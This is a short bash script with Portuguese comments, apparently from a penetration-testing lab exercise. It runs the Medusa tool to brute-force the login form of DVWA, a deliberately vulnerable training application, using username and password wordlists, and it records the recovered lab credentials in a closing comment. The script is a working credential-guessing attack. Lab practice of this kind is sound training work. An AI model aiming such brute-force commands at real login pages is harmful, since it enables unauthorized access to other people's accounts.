#!/usr/bin/env bash
# Automacao de tentativas no formulario web do DVWA com Medusa (modulo HTTP).
# Uso: bash 03_dvwa_bruteforce.sh <IP_ALVO>
set -euo pipefail
ALVO="${1:-192.168.23.128}"

# PAGE  -> caminho do formulario de login
# FORM  -> corpo do POST, com ^USER^ e ^PASS^ substituidos pela wordlist
# FAIL  -> texto que a pagina retorna quando o login falha (deteccao de erro)
medusa -h "${ALVO}" -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' \
  -t 6

# Credenciais obtidas no formulario: user / msfadmin
